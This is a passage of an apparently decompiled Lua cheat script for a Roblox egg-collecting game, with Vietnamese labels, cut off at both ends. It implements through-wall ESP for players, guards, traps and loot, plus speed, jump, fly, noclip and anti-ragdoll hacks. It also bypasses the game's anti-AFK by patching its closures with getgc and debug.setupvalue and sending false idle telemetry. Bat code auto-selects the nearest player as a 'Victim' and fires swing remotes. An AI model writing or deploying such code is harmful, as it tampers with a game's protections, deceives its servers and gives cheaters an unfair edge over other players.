	local playerGui = Players.LocalPlayer:FindFirstChildOfClass("PlayerGui")

	if not playerGui then
		return nil
	end

	local folder = Instance.new("Folder")
	folder.Name = HttpService:GenerateGUID(false)
	folder.Parent = playerGui
	tbl20.Folder = folder
	return folder
end

tbl20.Create = function(parent)
	local billboardGui = Instance.new("BillboardGui")
	billboardGui.Size = UDim2.new(0, 210, 0, 38)
	billboardGui.StudsOffsetWorldSpace = Vector3.new(0, 3.5, 0)
	billboardGui.AlwaysOnTop = true
	billboardGui.LightInfluence = 0
	billboardGui.ResetOnSpawn = false
	local textLabel = Instance.new("TextLabel")
	textLabel.BackgroundTransparency = 1
	textLabel.Size = UDim2.new(1, 0, 0, 20)
	textLabel.Font = Enum.Font.GothamBold
	textLabel.TextSize = 14
	textLabel.TextStrokeTransparency = 0.35
	textLabel.TextTruncate = Enum.TextTruncate.AtEnd
	textLabel.Parent = billboardGui
	local textLabel2 = Instance.new("TextLabel")
	textLabel2.BackgroundTransparency = 1
	textLabel2.Position = UDim2.new(0, 0, 0, 19)
	textLabel2.Size = UDim2.new(1, 0, 0, 17)
	textLabel2.Font = Enum.Font.GothamMedium
	textLabel2.TextSize = 12
	textLabel2.TextColor3 = Color3.new(0.92156863212585449, 0.92156863212585449, 0.94117647409439087)
	textLabel2.TextStrokeTransparency = 0.35
	textLabel2.TextTruncate = Enum.TextTruncate.AtEnd
	textLabel2.Parent = billboardGui
	billboardGui.Parent = parent
	return { Billboard = billboardGui, Title = textLabel, Info = textLabel2 }
end

tbl20.Drop = function(arg)
	local v = tbl20.Entries[arg]

	if v then
		for _, v2 in pairs({ v.Billboard, v.Anchor, v.Highlight }) do
			pcall(v2.Destroy, v2)
		end

		tbl20.Entries[arg] = nil
		return
	end
end

tbl20.Glow = function(arg, parent, adornee, fillColor)
	if adornee then
		local highlight

		if arg.Highlight then
			if not arg.Highlight.Parent then
				highlight = Instance.new("Highlight")
				highlight.FillTransparency = 0.65
				highlight.OutlineTransparency = 0
				highlight.DepthMode = Enum.HighlightDepthMode.AlwaysOnTop
				highlight.Parent = parent
				arg.Highlight = highlight
			end
		else
			highlight = Instance.new("Highlight")
			highlight.FillTransparency = 0.65
			highlight.OutlineTransparency = 0
			highlight.DepthMode = Enum.HighlightDepthMode.AlwaysOnTop
			highlight.Parent = parent
			arg.Highlight = highlight
			arg.Highlight.Adornee = adornee
			arg.Highlight.FillColor = fillColor
			arg.Highlight.OutlineColor = fillColor
			return
		end

		arg.Highlight.Adornee = adornee
		arg.Highlight.FillColor = fillColor
		arg.Highlight.OutlineColor = fillColor
		return
	end

	if arg.Highlight then
		arg.Highlight:Destroy()
		arg.Highlight = nil
	end
end

tbl20.Mark = function(arg, worldPosition, textColor3, arg2, arg3, arg4)
	local v = tbl20.Container()

	if v then
		local v2 = tbl20.Entries[arg]

		if v2 then
			if not v2.Billboard.Parent then
				tbl20.Drop(arg)
				v2 = tbl20.Create(v)
				tbl20.Entries[arg] = v2
			end
		else
			v2 = tbl20.Create(v)
			tbl20.Entries[arg] = v2
		end

		local anchor

		if typeof(worldPosition) == "Vector3" then
			if v2.Anchor then
				if not v2.Anchor.Parent then
					v2.Anchor = Instance.new("Attachment")
					v2.Anchor.Parent = Workspace.Terrain
				end
			else
				v2.Anchor = Instance.new("Attachment")
				v2.Anchor.Parent = Workspace.Terrain
			end

			v2.Anchor.WorldPosition = worldPosition
			anchor = v2.Anchor
		else
			anchor = worldPosition
		end

		if v2.Billboard.Adornee ~= anchor then
			v2.Billboard.Adornee = anchor
		end

		local v3 = tbl25.Locale.Text(arg2)
		local v4 = tbl25.Locale.Text(arg3)
		local v5, v6

		if v2.Title.Text == v3 then
			local v7 = v2
			v5 = v4
			v6 = v7
		else
			local v7 = v2
			v5 = v4
			v7.Title.Text = v3
			v6 = v7
		end

		local v7

		if v6.Info.Text == v5 then
			v7 = v6
		else
			v6.Info.Text = v5
			v7 = v6
		end

		v7.Title.TextColor3 = textColor3
		v7.Seen = tbl20.Tick
		tbl20.Glow(v7, v, arg4, textColor3)
		return
	end
end

tbl20.Sweep = function()
	for k, entry in pairs(tbl20.Entries) do
		if entry.Seen ~= tbl20.Tick then
			tbl20.Drop(k)
		end
	end
end

tbl20.Clear = function()
	for k in pairs(tbl20.Entries) do
		tbl20.Drop(k)
	end

	if tbl20.Folder then
		pcall(tbl20.Folder.Destroy, tbl20.Folder)
		tbl20.Folder = nil
	end
end

tbl20.Key = function(arg)
	local v = tbl20.Ids[arg]
	if v then
		return v
	end
	tbl20.Serial = tbl20.Serial + 1
	tbl20.Ids[arg] = tostring(tbl20.Serial)
	return tbl20.Ids[arg]
end

tbl20.Distance = function(arg, arg2)
	local magnitude = (arg - arg2.Position).Magnitude
	if magnitude >= 1000 then
		return string.format("%.1fk m", magnitude / 1000)
	end
	return math.floor(magnitude) .. "m"
end

tbl20.Tint = function(arg)
	local v = tbl20.Tints[arg]
	if v then
		return v
	end
	local Rarity = tbl4.Require("Data.Rarity")

	if Rarity then
		Rarity = Rarity.Rarities and Rarity.Rarities[arg]
	end

	Rarity = Rarity and Rarity.Color

	if typeof(Rarity) == "ColorSequence" then
		Rarity = Rarity.Keypoints[1].Value
	end

	if typeof(Rarity) ~= "Color3" then
		Rarity = Color3.new(1, 1, 1)
	end

	tbl20.Tints[arg] = Rarity
	return Rarity
end

tbl20.Records = function()
	if tbl20.Cache then
		local cacheAt = tbl20.CacheAt
		if os.clock() - cacheAt < 0.4 then
			return tbl20.Cache
		end
	end

	local ok, result = pcall(tbl10.Records)
	local tbl41 = {}
	local v = ipairs
	local tbl42, v2, v3

	if ok then
		local v4 = result
		local v5 = tbl41
		local v6 = v

		if type(v4) == "table" then
			if v4 then
				local v7 = v6
				tbl42 = v4
				local v8 = v5
				v2 = v7
				v3 = v8
			else
				v3 = v5
				v2 = v6
				tbl42 = {}
			end
		else
			v3 = v5
			v2 = v6
			tbl42 = {}
		end
	else
		v3 = tbl41
		v2 = v
		tbl42 = {}
	end

	for _, v4 in v2(tbl42) do
		if type(v4) == "table" and v4.Uid then
			table.insert(v3, v4)
		end
	end

	tbl20.Cache = v3
	tbl20.CacheAt = os.clock()
	return v3
end

tbl20.State = function(arg)
	local ok, result = pcall(tbl10.State, arg)
	local state

	if ok then
		state = result or arg.State
	else
		state = arg.State
		return state
	end

	return state
end

tbl20.Where = function(arg)
	local ok, result = pcall(tbl10.Where, arg)
	local pos

	if ok then
		pos = result

		if typeof(pos) == "Vector3" then
			pos = pos or arg.Pos
		else
			pos = arg.Pos
			return pos
		end
	else
		pos = arg.Pos
		return pos
	end

	return pos
end

tbl20.EggModel = function(arg)
	local areaEggSlotsClient = Workspace:FindFirstChild("AreaEggSlotsClient")
	return Workspace:FindFirstChild(arg) or areaEggSlotsClient and areaEggSlotsClient:FindFirstChild(arg)
end

tbl20.TargetUid = function()
	local target = tbl11.Target
	if type(target) == "table" then
		return target.Uid
	end
	return target
end

tbl20.EggShown = function(arg, arg2)
	local v = tbl20.State(arg)

	if v ~= "Slot" and v ~= "Dropped" then
		return nil
	end

	if arg.Uid ~= arg2 then
		local ok, result = pcall(tbl10.Passes, arg)

		if ok and not result then
			return nil
		end
	end

	return tbl20.Where(arg)
end

tbl20.Egg = function(arg, arg2)
	local entry = arg.Entry
	local rarity = entry.Rarity or ""
	local target

	if arg.Target then
		target = tbl20.Colors.Target or tbl20.Tint(rarity)
	else
		target = tbl20.Tint(rarity)
	end

	local str

	if arg.Target then
		str = "► "
	else
		str = ""
	end

	local str2 = str .. tostring(entry.Category)

	if rarity == "" then
		rarity = "?"
	end

	local str3 = rarity .. " · $" .. tbl4.Format(arg.Rate) .. "/s · " .. tbl20.Distance(arg.Pos, arg2)

	if tbl20.State(entry) == "Dropped" then
		str3 ..= " · rơi"
	end

	local mark = tbl20.Mark
	local str4 = "egg" .. entry.Uid
	local n = arg.Pos + Vector3.new(0, 1, 0)
	local v

	if arg.Target then
		v = tbl20.EggModel(entry.Uid) or nil
	else
		v = nil
		mark(str4, n, target, str2, str3, v)
		return
	end

	mark(str4, n, target, str2, str3, v)
end

tbl20.Eggs = function(arg)
	local v = tbl20.TargetUid()
	local tbl41 = {}
	local v2, v3, v4 = ipairs(tbl20.Records())

	for _, v7 in v2, v3, v4 do
		local v8 = v
		local v9 = tbl41
		local v10 = v8
		local v11 = tbl20.EggShown(v7, v10)

		if v11 then
			local v12 = v9

			v = v10
			tbl41 = v12
			local v16 = v11

			local insert = table.insert
			local tbl42 = { Entry = v7, Pos = v16 }
			local num = tonumber(v7.Rate)
			local v21, v22, rate, v23, v24, v25, v26

			if num then
				v21 = insert
				v22 = tbl42
				rate = num
			else
				v21 = insert
				v22 = tbl42

				rate = 0
			end

			v22.Rate = rate
			v22.Target = v7.Uid == v
			v21(tbl41, v22)
		else
			local v12 = v9
			v = v10
			tbl41 = v12
		end
	end

	local v7 = tbl41

	table.sort(v7, function(arg2, arg3)
		if arg2.Target == arg3.Target then
			return arg2.Rate > arg3.Rate
		end
		return arg2.Target
	end)

	for idx = 1, math.min(#v7, tbl.EspEggLimit) + 0 do
		tbl20.Egg(v7[idx], arg)
	end
end

tbl20.Player = function(arg, arg2, arg3)
	if arg == Players.LocalPlayer then
		return
	end
	local character = arg.Character
	local head = character and character:FindFirstChild("Head")

	if head then
		local v = arg3[arg.UserId]
		local tool = character:FindFirstChildOfClass("Tool")
		local v2 = tbl20.Distance(head.Position, arg2)
		local v3, str

		if v then
			v3 = tool
			str = v2 .. " · " .. tostring(v.Category) .. " $" .. tbl4.Format(tonumber(v.Rate) or 0) .. "/s"
		else
			v3 = tool
			str = v2

			if arg:GetAttribute("HalloweenCarrying") then
				str ..= " · cầm trứng Halloween"
			end
		end

		if (tonumber(arg:GetAttribute("RagdollEndTime")) or 0) > Workspace:GetServerTimeNow() then
			str ..= " · đang ngã"
		end

		local displayName = arg.DisplayName
		local v4, v5, str2

		if v3 then
			if v3:GetAttribute("IsBat") == true then
				v4 = str
				v5 = displayName
				str2 = " · cầm gậy"
			else
				v4 = str
				v5 = displayName
				str2 = ""
			end
		else
			v4 = str
			v5 = displayName
			str2 = ""
		end

		local str3 = v5 .. str2
		local mark = tbl20.Mark
		local str4 = "plr" .. arg.UserId
		local carrier

		if v then
			carrier = tbl20.Colors.Carrier or tbl20.Colors.Player
		else
			carrier = tbl20.Colors.Player
		end

		local v6

		if v then
			v6 = character or nil
		else
			v6 = nil
			mark(str4, head, carrier, str3, v4, v6)
			return
		end

		mark(str4, head, carrier, str3, v4, v6)
		return
	end
end

tbl20.Players = function(arg)
	local tbl41 = {}

	for _, v in ipairs(tbl20.Records()) do
		if v.Carrier and tbl20.State(v) == "Carried" then
			tbl41[v.Carrier] = v
		end
	end

	for _, player in ipairs(Players:GetPlayers()) do
		tbl20.Player(player, arg, tbl41)
	end
end

tbl20.GuardSpeed = function(arg)
	local v = tbl20.Speeds[arg]
	if v then
		return v
	end
	local Guards = tbl4.Require("Data.Guards")
	local v2 = pairs
	local v3, directory

	if Guards then
		local v4 = Guards
		v3 = v2
		directory = v4.Directory or {}
	else
		v3 = v2
		directory = {}
	end

	local v4, v5, v6 = v3(directory)
	local n = 0

	for k, v7 in v4, v5, v6 do
		if string.sub(k, 1, #arg) == arg and type(v7) == "table" and type(v7.WalkSpeed) == "number" then
			n = math.max(n, v7.WalkSpeed)
		end
	end

	if n > 0 then
		tbl20.Speeds[arg] = n
	end

	return n
end

tbl20.Guard = function(arg, arg2, arg3)
	local guard = arg:FindFirstChild("Guard")
	guard = guard and guard:FindFirstChild("HumanoidRootPart")

	if guard then
		local v = tbl20.GuardSpeed(arg.Name)
		local flag = v > 0
		local flag2, v2

		if flag then
			local v3 = v
			flag2 = v >= arg3
			v2 = v3
		else
			local v3 = v
			flag2 = flag
			v2 = v3
		end

		local n = math.floor(v2)
		local str

		if flag2 then
			str = " · đuổi kịp bạn"
		else
			str = ""
		end

		local str2 = "Tốc độ " .. n .. str .. " · " .. tbl20.Distance(guard.Position, arg2)
		local mark = tbl20.Mark
		local str3 = "guard" .. arg.Name
		local v3, v4, v5, danger

		if flag2 then
			v3 = str2
			v4 = mark
			v5 = str3
			danger = tbl20.Colors.Danger or tbl20.Colors.Guard
		else
			v3 = str2
			v4 = mark
			v5 = str3
			danger = tbl20.Colors.Guard
			v4(v5, guard, danger, "Bảo vệ · " .. arg.Name, v3)
			return
		end

		v4(v5, guard, danger, "Bảo vệ · " .. arg.Name, v3)
		return
	end
end

tbl20.Guards = function(arg)
	local world = Workspace:FindFirstChild("World")
	world = world and world:FindFirstChild("Areas")
	world = world and world:FindFirstChild("GuardAreas")
	local n = tbl6.WalkSpeed() * 0.956 * (tonumber(tbl.CarryBoost) or 1)
	local v = ipairs
	local v2, v3, tbl41

	if world then
		local children = world:GetChildren()

		if children then
			v2 = n
			v3 = v
			tbl41 = children
		else
			v2 = n
			v3 = v
			tbl41 = {}
		end
	else
		v2 = n
		v3 = v
		tbl41 = {}
	end

	for _, v4 in v3(tbl41) do
		tbl20.Guard(v4, arg, v2)
	end
end

tbl20.Trap = function(arg, arg2)
	local basePart

	if arg:IsA("BasePart") then
		basePart = arg or arg:FindFirstChildWhichIsA("BasePart", true)
	else
		basePart = arg:FindFirstChildWhichIsA("BasePart", true)
	end

	if basePart then
		local str = tostring(arg:GetAttribute("Owner") or "?")
		local flag = str == Players.LocalPlayer.Name
		local mark = tbl20.Mark
		local str2 = "trap" .. tbl20.Key(arg)
		local v, v2, v3, mine

		if flag then
			v = flag
			v2 = mark
			v3 = str2
			mine = tbl20.Colors.Mine or tbl20.Colors.Trap
		else
			v = flag
			v2 = mark
			v3 = str2
			mine = tbl20.Colors.Trap
		end

		local v4, v5, v6, str3

		if v then
			v4 = v2
			v5 = v3
			v6 = mine
			str3 = "Bẫy của bạn"
		else
			local v7 = v2
			local v8 = v3
			local v9 = mine
			local str4 = "Bẫy · " .. str
			v4 = v7
			v5 = v8
			v6 = v9
			str3 = str4
		end

		v4(v5, basePart, v6, str3, tbl20.Distance(basePart.Position, arg2))
		return
	end
end

tbl20.Traps = function(arg)
	for _, v in ipairs(CollectionService:GetTagged("PlacedTrap")) do
		tbl20.Trap(v, arg)
	end
end

tbl20.Owner = function(arg)
	for _, player in ipairs(Players:GetPlayers()) do
		if player.Name == arg then
			return player
		end

		if player.DisplayName == arg then
			return player
		end
	end

	return nil
end

tbl20.Sign = function(arg)
	local v = tbl20.Signs[arg]

	if v and v.Label.Parent then
		return v
	end

	local plotSign = arg:FindFirstChild("PlotSign", true)
	local playerName = plotSign and plotSign:FindFirstChild("PlayerName", true)

	if not playerName then
		return nil
	end

	if not playerName:IsA("TextLabel") then
		return nil
	end

	tbl20.Signs[arg] = { Sign = plotSign, Label = playerName }
	return tbl20.Signs[arg]
end

tbl20.Plot = function(arg, arg2, arg3)
	local v = tbl20.Sign(arg)
	local text

	if v then
		text = v.Label.Text or ""
	else
		text = ""
	end

	if text == "" then
		return
	end
	local sign = v.Sign
	sign = arg:FindFirstChild("CenterPoint") or sign
	local position

	if sign:IsA("BasePart") then
		position = sign.Position or sign:GetPivot().Position
	else
		position = sign:GetPivot().Position
	end

	local leaderstats = tbl20.Owner(text)
	leaderstats = leaderstats and leaderstats:FindFirstChild("leaderstats")
	leaderstats = leaderstats and leaderstats:FindFirstChild("Money/s")
	local n

	if leaderstats then
		n = tonumber(leaderstats.Value) or 0
	else
		n = 0
	end

	local flag = arg == arg3
	local mark = tbl20.Mark
	local str = "plot" .. tbl20.Key(arg)
	local n2 = position + Vector3.new(0, 10, 0)
	local mine

	if flag then
		mine = tbl20.Colors.Mine or tbl20.Colors.Plot
	else
		mine = tbl20.Colors.Plot
	end

	local v2, v3, v4, v5, str2

	if flag then
		v2 = mark
		v3 = str
		v4 = n2
		v5 = mine
		str2 = "Nhà bạn · "
	else
		v2 = mark
		v3 = str
		v4 = n2
		v5 = mine
		str2 = "Nhà · "
	end

	v2(v3, v4, v5, str2 .. text, "$" .. tbl4.Format(n) .. "/s · " .. tbl20.Distance(position, arg2))
end

tbl20.Plots = function(arg)
	local plots = Workspace:FindFirstChild("Plots")
	local v = tbl6.Plot()
	local v2 = ipairs
	local v3, v4, children

	if plots then
		local v5 = v2
		local v6 = plots
		local v7 = v
		v3 = v5
		v4 = v7
		children = v6:GetChildren() or {}
	else
		v4 = v
		v3 = v2
		children = {}
	end

	for _, child in v3(children) do
		tbl20.Plot(child, arg, v4)
	end
end

tbl20.WorldEggs = function()
	if tbl20.HalloweenFolder and tbl20.HalloweenFolder.Parent then
		return tbl20.HalloweenFolder
	end

	if not tbl2.Every("EspWorldEggs", 3) then
		return nil
	end

	local ok, result = pcall(function()
		local halloweenDimension

		if tbl19.Map then
			halloweenDimension = tbl19.Map() or Workspace:FindFirstChild("HalloweenDimension")
		else
			halloweenDimension = Workspace:FindFirstChild("HalloweenDimension")
			return halloweenDimension
		end

		return halloweenDimension
	end)

	if ok then
		ok = result

		if ok then
			ok = ok:FindFirstChild("WorldEggs") or ok:FindFirstChild("WorldEggs", true)
		end
	end

	local v = tbl20
	local v2, v3

	if ok then
		local v4 = ok
		v2 = v
		v3 = v4
	else
		v2 = v
		v3 = nil
	end

	v2.HalloweenFolder = v3
	return tbl20.HalloweenFolder
end

tbl20.HalloweenEgg = function(arg, arg2)
	local attribute = arg:GetAttribute("HalloweenEggUid")

	if attribute then
		if not arg:IsA("Model") then
			return
		end

		if not tbl19.Pickable(arg) then
			return
		end

		local n = tonumber(arg:GetAttribute("Zone")) or 0
		local str = tostring(arg:GetAttribute("PreparedSourceName") or "Trứng Halloween")
		local flag = string.find(str, "Royal", 1, true) ~= nil
		local colors = tbl20.Colors
		local zone1, zone3, zone2

		if flag then
			local royal = colors.Royal

			if royal then
				zone1 = royal
			elseif n >= 3 then
				zone3 = colors.Zone3

				if zone3 then
					zone1 = zone3
				elseif n == 2 then
					zone2 = colors.Zone2
					zone1 = zone2 or colors.Zone1
				else
					zone1 = colors.Zone1
				end
			elseif n == 2 then
				zone2 = colors.Zone2
				zone1 = zone2 or colors.Zone1
			else
				zone1 = colors.Zone1
			end
		elseif n >= 3 then
			zone3 = colors.Zone3

			if zone3 then
				zone1 = zone3
			elseif n == 2 then
				zone2 = colors.Zone2
				zone1 = zone2 or colors.Zone1
			else
				zone1 = colors.Zone1
			end
		elseif n == 2 then
			zone1 = colors.Zone2 or colors.Zone1
		else
			zone1 = colors.Zone1
		end

		local mark = tbl20.Mark
		local str2 = "hw" .. tostring(attribute)
		local position = arg:GetPivot().Position
		local str3 = "Khu " .. n .. " · " .. tbl20.Distance(arg:GetPivot().Position, arg2)
		local v, v2, v3, v4, v5, v6

		if flag then
			v = zone1
			v2 = mark
			v3 = str2
			v4 = position
			v5 = str3
			v6 = arg or nil
		else
			v = zone1
			v2 = mark
			v3 = str2
			v4 = position
			v5 = str3
			v6 = nil
			v2(v3, v4, v, str, v5, v6)
			return
		end

		v2(v3, v4, v, str, v5, v6)
		return
	end
end

tbl20.Halloween = function(arg)
	local v = tbl20.WorldEggs()
	local v2 = ipairs
	local v3, children

	if v then
		local v4 = v
		v3 = v2
		children = v4:GetChildren() or {}
	else
		v3 = v2
		children = {}
	end

	for _, child in v3(children) do
		tbl20.HalloweenEgg(child, arg)
	end
end

tbl20.Step = function()
	tbl20.Tick = tbl20.Tick + 1
	local V = tbl6.Root()
	if V then
		local M, Y, N = {}, {}, tbl.EggEsp
		do
			(function(V, S, ...)
				local M = table.pack(...)
				table.move(M, 1, M.n, S + 1, V)
			end)(Y, 0, N, tbl20.Eggs)
		end
		local o, E = {}, tbl.PlayerEsp
		do
			(function(V, S, ...)
				local M = table.pack(...)
				table.move(M, 1, M.n, S + 1, V)
			end)(o, 0, E, tbl20.Players)
		end
		E, N = {}, tbl.GuardEsp
		do
			(function(V, S, ...)
				local M = table.pack(...)
				table.move(M, 1, M.n, S + 1, V)
			end)(E, 0, N, tbl20.Guards)
		end
		local i, A = {}, tbl.TrapEsp
		do
			(function(V, S, ...)
				local M = table.pack(...)
				table.move(M, 1, M.n, S + 1, V)
			end)(i, 0, A, tbl20.Traps)
		end
		N, A = {}, tbl.PlotEsp
		do
			(function(V, S, ...)
				local M = table.pack(...)
				table.move(M, 1, M.n, S + 1, V)
			end)(N, 0, A, tbl20.Plots)
		end
		local A, c = {}, tbl.HalloweenEsp
		do
			(function(V, S, ...)
				local M = table.pack(...)
				table.move(M, 1, M.n, S + 1, V)
			end)(A, 0, c, tbl20.Halloween)
		end
		do
			(function(V, S, ...)
				local M = table.pack(...)
				table.move(M, 1, M.n, S + 1, V)
			end)(M, 0, Y, o, E, i, N, A)
		end
		Y = ipairs
		for D, D in Y(M) do
			if D[1] then
				A, i = pcall(D[2], V)
				if not A and tbl2.Every("EspError", 10) then
					tbl2.Log("WARN", "ESP: " .. tostring(i))
				end
			end
		end
	end
	tbl20.Sweep()
end
tbl21.Ghosted = setmetatable({}, { __mode = "k" })
tbl21.Watched = setmetatable({}, { __mode = "k" })
tbl21.Swings = 0
tbl21.Renders = { "ClientRenderedAssets", "PlacedEggRenders" }
tbl21.Places = { Home = "nhà", Treadmill = "máy chạy", Line = "vạch kẻ" }
tbl21.RealSpeed = tbl6.WalkSpeed

tbl6.WalkSpeed = function()
	if tbl.WalkSpeedOn and tbl21.BaseSpeed then
		return tbl21.BaseSpeed
	end

	return tbl21.RealSpeed()
end

tbl21.Down = function(arg)
	return (tonumber(arg:GetAttribute("RagdollEndTime")) or 0) > Workspace:GetServerTimeNow()
end

tbl21.Unragdoll = function(arg)
	local v = tbl6.Root()

	if v then
		if v.Anchored then
			return
		end
		arg:SetStateEnabled(Enum.HumanoidStateType.FallingDown, false)
		arg:SetStateEnabled(Enum.HumanoidStateType.Ragdoll, false)

		if arg.PlatformStand then
			arg.PlatformStand = false
		end

		local state = arg:GetState()

		if state == Enum.HumanoidStateType.Physics then
			arg:ChangeState(Enum.HumanoidStateType.GettingUp)
		elseif state == Enum.HumanoidStateType.Ragdoll then
			arg:ChangeState(Enum.HumanoidStateType.GettingUp)
			return
		elseif state == Enum.HumanoidStateType.FallingDown then
			arg:ChangeState(Enum.HumanoidStateType.GettingUp)
			return
		end

		return
	end
end

tbl21.Tune = function()
	local D = tbl6.Humanoid()
	if D then
		if D.Health <= 0 then
			return
		end
	else
		return
	end
	if Players.LocalPlayer:GetAttribute("RaceId") then
		return
	end
	if D.WalkSpeed ~= tbl21.Applied then
		tbl21.BaseSpeed = D.WalkSpeed
	end
	tbl21.Applied = nil
	if tbl.WalkSpeedOn then
		local V = tbl7.Moving or tbl11.Carrying
		local S = V and tbl21.BaseSpeed or tbl.WalkSpeed
		if S and D.WalkSpeed ~= S then
			D.WalkSpeed = S
		end
		tbl21.Applied = S
	end
	if tbl.JumpPowerOn then
		if tbl21.JumpOwner ~= D then
			tbl21.JumpOwner = D
			tbl21.BaseJump = { D.UseJumpPower, D.JumpPower }
		end
		D.UseJumpPower = true
		D.JumpPower = tbl.JumpPower
	end
	if tbl.AntiRagdoll then
		tbl21.Unragdoll(D)
	end
end

tbl21.Unjump = function()
	local v = tbl6.Humanoid()
	local baseJump = tbl21.BaseJump
	local jumpOwner = tbl21.JumpOwner
	tbl21.JumpOwner = nil

	if v then
		local v2 = baseJump
		local v3 = jumpOwner
		local v4 = v2

		if not v4 then
			return
		end

		if v3 ~= v then
			return
		end

		v.UseJumpPower = v4[1]
		v.JumpPower = v4[2]
		return
	end
end

tbl21.FlyStep = function()
	local D, Y, N = tbl6.Root(), tbl6.Humanoid(), Workspace.CurrentCamera
	if D then
		if not Y then
			return
		end

		if not N then
			return
		end
	else
		return
	end
	if tbl7.Moving then
		return
	elseif D.Anchored then
		return
	end
	if not (tbl7.Field(D.Position)) then
		return
	end
	local V = Y.MoveDirection
	local S = V.Magnitude > 0 and N.CFrame.LookVector.Y or 0
	S = if UserInputService:IsKeyDown(Enum.KeyCode.Space) then 1 else if Y.Jump then 1 else S
	S = if UserInputService:IsKeyDown(Enum.KeyCode.LeftControl) then -1 else S
	D.AssemblyLinearVelocity = Vector3.new(V.X, S, V.Z) * tbl.FlySpeed
end
tbl21.Fly = function()
	if not tbl.Fly then
		return
	end
	while true do
		local D = tbl.Fly and tbl2.Running
		if not D then
			break
		end
		RunService.Heartbeat:Wait()
		tbl21.FlyStep()
	end
	local D = tbl6.Root()
	if not D then
		return
	end
	D.AssemblyLinearVelocity = Vector3.new(0.0, 0.0, 0.0)
end

tbl21.Phase = function(arg)
	if arg:IsA("BasePart") then
		if not arg.CanCollide then
			return
		end

		tbl21.Ghosted[arg] = true
		arg.CanCollide = false
		return
	end
end

tbl21.Noclip = function()
	if not tbl.Noclip then
		return
	end
	while true do
		local D = tbl.Noclip and tbl2.Running
		if not D then
			break
		end
		RunService.Stepped:Wait()
		local V, S = tbl6.Character(), ipairs
		D = V and V:GetDescendants() or {}
		for V, V in S(D) do
			tbl21.Phase(V)
		end
	end
	local D = pairs
	for V in D(tbl21.Ghosted) do
		if V.Parent then
			V.CanCollide = true
		end
	end
	table.clear(tbl21.Ghosted)
end

tbl21.Jump = function()
	if tbl.InfiniteJump then
		if not tbl2.Every("InfiniteJump", 0.15) then
			return
		end

		local v = tbl6.Humanoid()

		if not v then
			return
		end

		if v.Health <= 0 then
			return
		end
		v:ChangeState(Enum.HumanoidStateType.Jumping)
		return
	end
end

tbl21.AfkNoop = setmetatable({}, {
	__index = function()
		return function() end
	end,
})

tbl21.AfkPatch = function(arg)
	if type(arg) == "function" then
		if not islclosure(arg) then
			return
		end

		local ok, result = pcall(debug.info, arg, "s")

		if not ok then
			return
		end

		local v = result

		if type(v) ~= "string" then
			return
		end

		if not string.find(v, "AntiAFK", 1, true) then
			return
		end

		local ok2, result2 = pcall(debug.getupvalues, arg)

		if not ok2 then
			return
		end

		local v2 = result2

		if type(v2) ~= "table" then
			return
		end

		local now = os.clock()
		local v3, v4, v5 = pairs(v2)
		local v6 = now

		for k, v9 in v3, v4, v5 do
			local flag = typeof(v9) == "Instance"
			local flag2, v10, v11, v12, v13

			if flag then
				flag2 = v9.ClassName == "TeleportService"
			else
				flag2 = flag
			end

			if flag2 then
				pcall(debug.setupvalue, arg, k, tbl21.AfkNoop)
			else
				if type(v9) == "number" and v9 > 60 and v9 > v6 - 7200 and v9 <= v6 then
					pcall(debug.setupvalue, arg, k, v6)
				end
			end
		end

		return
	end
end

tbl21.AntiAfk = function()
	if getconnections then
		local ok, result = pcall(getconnections, Players.LocalPlayer.Idled)
		local v = ipairs
		local v2, tbl41

		if ok then
			local v3 = result
			local v4 = v

			if type(v3) == "table" then
				if v3 then
					local v5 = v3
					v2 = v4
					tbl41 = v5
				else
					v2 = v4
					tbl41 = {}
				end
			else
				v2 = v4
				tbl41 = {}
			end
		else
			v2 = v
			tbl41 = {}
		end

		for _, v3 in v2(tbl41) do
			pcall(v3.Disable, v3)
		end
	end

	if tbl2.Every("AfkActive", 45) then
		tbl3.Fire("RE/Telemetry/SubmitIdleState", false)
		tbl3.Fire("RE/IdleRescue/SubmitIdleFlag", false)
	end

	if tbl2.Every("AfkPatch", 120) then
		if not getgc then
			return
		end

		if not islclosure then
			return
		end

		if not debug.getupvalues then
			return
		end

		if not debug.setupvalue then
			return
		end

		local ok, result = pcall(getgc, false)

		if not ok then
			return
		end

		local v = result

		if type(v) ~= "table" then
			return
		end

		for _, v2 in ipairs(v) do
			tbl21.AfkPatch(v2)
		end

		return
	end
end

tbl21.Bat = function()
	local localPlayer = Players.LocalPlayer

	for _, v in ipairs({ localPlayer.Character, localPlayer:FindFirstChildOfClass("Backpack") }) do
		for _, child in ipairs(v:GetChildren()) do
			if child:IsA("Tool") and child:GetAttribute("IsBat") == true then
				return child
			end
		end
	end

	return nil
end

tbl21.BatRange = function(arg)
	local Gears = tbl4.Require("Data.Gears")

	if Gears then
		local directory = Gears.Directory

		if directory then
			Gears = Gears.Directory[arg:GetAttribute("GearName") or arg.Name]
		else
			Gears = directory
		end
	end

	local batControllerData = type(Gears) == "table" and Gears.BatControllerData
	local n

	if type(batControllerData) == "table" then
		n = tonumber(batControllerData.RangeBonus) or 0
	else
		n = 0
		return 15 + n - 3
	end

	return 15 + n - 3
end

tbl21.Reach = function(arg, arg2)
	if arg == Players.LocalPlayer then
		return nil
	end

	if tbl21.Down(arg) then
		return nil
	end
	local character = arg.Character
	local humanoid

	if character then
		local v = character
		character = character:FindFirstChild("HumanoidRootPart")
		humanoid = v
	else
		humanoid = character
	end

	humanoid = humanoid and humanoid:FindFirstChildOfClass("Humanoid")

	if not character then
		return nil
	end

	if not humanoid then
		return nil
	end

	if humanoid.Health <= 0 then
		return nil
	end
	return (character.Position - arg2.Position).Magnitude
end

tbl21.Victim = function(arg, arg2)
	local v, v2, v3 = ipairs(Players:GetPlayers())
	local v4 = arg2
	local v5 = v
	local v6 = nil

	for _, v9 in v5, v2, v3 do
		local v10 = tbl21.Reach(v9, arg)

		if v10 then
			local v11 = v4

			local v15 = v6
			local v16 = v10
			local v17 = v11

			if v16 < v17 then
				v4 = v16
				v6 = v9
			else
				local v22 = v15
				v4 = v17
				v6 = v22
			end
		end
	end

	return v6
end

tbl21.Swing = function(arg, arg2)
	local v = tbl6.Character()
	local v2 = tbl6.Humanoid()

	if not v then
		return false
	end

	if not v2 then
		return false
	end

	if arg.Parent == v then
		if os.clock() - (tbl21.HeldAt or 0) < 0.4 then
			return false
		end

		if arg:GetAttribute("CooldownActive") == true then
			return false
		end
		tbl21.Swings = tbl21.Swings + 1
		return tbl3.Fire(
			"RE/BatSwing/Trigger",
			arg2,
			string.format(
				"%d:%d:%d",
				Players.LocalPlayer.UserId,
				tbl21.Swings,
				math.floor(Workspace:GetServerTimeNow() * 1000)
			)
		)
